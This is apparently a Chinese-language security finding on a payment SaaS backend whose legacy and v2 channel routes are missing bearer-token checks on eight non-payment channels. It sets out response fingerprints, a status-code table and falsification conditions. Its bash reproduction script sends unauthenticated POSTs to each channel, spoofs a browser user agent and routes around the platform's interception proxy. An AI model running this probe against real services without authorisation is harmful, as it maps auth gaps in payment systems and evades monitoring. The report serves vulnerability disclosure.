# 支付 SaaS 收银台后端 legacy /api/v1/{channel} 路由族 Bearer 漏挂（15 渠道三态矩阵）

## 1. 指纹（先确认打的是同一类后端）
- 统一 JSON 信封：`{"ok":bool,"reason":"...","message":"...","meta":{"requestId":"<uuid>","instanceId":"<实例名>"}}`。
- 未知渠道统一 404，且两条路由族逐字节同构（仅 requestId 不同）：
  - `POST /api/v1/zz-nonexist-<rand>` → `404 / 170B {"ok":false,"reason":"channel-not-found","message":"unknown channel: ..."}`
  - `POST /api/v2/channels/zz-nonexist-<rand>/invoke` → 同上
  ⇒ 因此「同渠道族内的 401/152 vs 400/284 vs 201 三态」本身就是鉴权挂载判据，不需要源码。
- 双入口：`:8788` 为 Express 直出，`:8789` 为 nginx 前置同一后端（同判据逐字节同构，前置层不修复）。

## 2. 前置条件
- 只需 HTTP 可达 + `Content-Type: application/json` + 空体 `{}`；零 Cookie / 零 Authorization / 零 token。
- 全程 `curl --noproxy '*'` 直连；串行间隔 ≥1.2s。走平台 mitm 代理会产生改写或空响应，是本类目标最常见的假阴性来源。
- 只发空体，不要补 token / CDK / 金额 / 回调 / 第三方参数（越界，且会把「漏挂」与「业务参数校验」混在一起）。

## 3. 判据表（三维不重叠）
| 状态码 / 长度 | 响应要点 | 含义 |
|---|---|---|
| 401 / 152B | `reason=unauthorized`, `message="missing bearer token"` | 鉴权守卫已正确挂载 |
| 400 / 284B | `reason=invalid-input`, `message="invalid channel payload"`, `details.issues[0]={"code":"invalid_type","expected":"string","received":"undefined","path":["token"],"message":"Required"}` | 守卫漏挂，请求已进入 Zod schema 校验 |
| 201 / 78B | `{"ok":true,"reason":"ok","message":"noop ok","data":{"echo":null,"attempt":1}}` | 守卫漏挂，且 handler 完整执行 |
| 201 / 122B | `{"ok":false,"reason":"invalid-input","message":"missing-email","data":{...,"messages":[]}}` | 守卫漏挂，且 handler 已执行到业务分支 |
| 404 / 170B | `reason=channel-not-found` | 渠道不存在（负控基线） |

## 4. 复现脚本（照抄可跑）
```bash
#!/usr/bin/env bash
# 零凭据、只发空体 {}；用法: bash payment_saas_legacy_channel_auth_matrix.sh http://<host>:8788
B="${1:-http://127.0.0.1:8788}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
CH=(noop ac-check pix-short pix-business totp-mfa subscription checkout-link inbox \
    paypal upi blik ideal kakaopay naverpay pix)

# 0) 负控：未知渠道必须 404 / 170B channel-not-found
curl -sS --noproxy '*' -m 10 -A "$UA" -X POST "$B/api/v1/zz-nonexist-$RANDOM" \
  -H 'Content-Type: application/json' -d '{}' -w '\n[baseline %{http_code} %{size_download}B]\n'
sleep 1.2

# 1) legacy 三态矩阵
for c in "${CH[@]}"; do
  out=$(curl -sS --noproxy '*' -m 10 -A "$UA" -X POST "$B/api/v1/$c" \
        -H 'Content-Type: application/json' -d '{}' -w '\n%{http_code} %{size_download}')
  code=$(printf '%s' "$out" | tail -n 1)
  body=$(printf '%s' "$out" | sed '$d')
  case "$code" in
    401*) verdict='GUARDED' ;;
    201*) verdict='MISSING+EXECUTED' ;;
    400*) if printf '%s' "$body" | grep -q '"path":\["token"\]'; then verdict='MISSING+SCHEMA'; else verdict='400(other)'; fi ;;
    *)    verdict='?' ;;
  esac
  printf '%-16s %-12s %s\n' "$c" "$code" "$verdict"
  printf '%s\n' "$body" | head -c 240; echo; echo
  sleep 1.2
done

# 2) SSE 对照：POST /api/v2/channels/{c}/stream，判据看帧不看状态码
for c in paypal upi blik ideal kakaopay naverpay pix; do
  echo "== $c"
  curl -sS --noproxy '*' -m 8 -A "$UA" -X POST "$B/api/v2/channels/$c/stream" \
    -H 'Content-Type: application/json' -H 'Accept: text/event-stream' -d '{}' | sed -n '1,12p'
  sleep 1.2
done
```

## 5. 判据与缺陷边界
- 真资金渠道 7 个（paypal / upi / blik / ideal / kakaopay / naverpay / pix）在 **legacy、v2 invoke、v2 stream 三族全部 401**。
- 漏挂 8 个：`noop`、`ac-check`、`pix-short`、`pix-business`、`totp-mfa`、`subscription`、`checkout-link`、`inbox`。
  - 其中 `noop`、`inbox` 走到 handler 并返回 201（`noop ok` / `missing-email`）；
  - 另 6 个（含 `ac-check`）进入 Zod schema，回 `path=["token"] Required`。
- 历史别名 `kakao-pay` / `naver-pay` 同样回 401/152B ⇒ 别名解析函数（resolveLegacyChannel）把历史名映射到同一 adapter，未引入鉴权旁路。
- 形态结论：不是全局中间件缺失，也不是 v2 单点实现遗漏，而是**非资金/工具渠道在两条挂载点上结构性漏挂**；修复必须同时覆盖 legacy router 与 v2 invoke（两者各自注册，共用同一批 adapter）。
- SSE 族：`POST /api/v2/channels/{c}/stream` 回 `201 Created` 仅因 SSE 先握手发头；实际帧序列为
  `event: hello` → `event: error data:{"reason":"unauthorized","message":"missing bearer token"}` → `event: done`，
  无 progress / result 帧、无上游请求。**只看 201 会误判为漏挂**，必须看帧。
- 镜像入口 `:8789`（nginx 前置）对 `/api/v1/{noop,inbox,pix-short,ac-check}` 与 `:8788` 逐字节同构 ⇒ 反向代理层不修复该缺陷。

## 6. 失败时的常见原因
1. 走了平台 mitm 代理：得到代理页 / 空体 / 000，误判成 401 或超时 —— 必带 `--noproxy '*'`。
2. 只测 `POST /api/v2/channels/{c}/invoke` 就下结论：legacy 旧 router 是另一处注册点，必须单独过一遍矩阵。
3. 只看状态码不看 body：`400` 若 `details.issues` 里不是 `path:["token"]` 的 Zod 结构，可能是别的校验层，不能算作「守卫漏挂」。
4. 把空体 `{}` 换成 `{"token":""}` 或带业务参数：400 可能来自 token 空值校验，证据链失效。
5. 对 SSE 族用状态码判定：201 是 SSE 握手码，鉴权结论只能从 `event: error` 帧读。

## 7. 证伪条件
任一 legacy 资金渠道返回非 `401/152B`；或 `400/284B` 的 `details` 属鉴权错误而非 Zod schema；或 `noop` / `inbox` 在零 Bearer 下回 401 —— 则本条不成立。实测三态在状态码、长度、reason 三个维度完全不重叠（`401/152` vs `400/284` vs `201/78|122`）。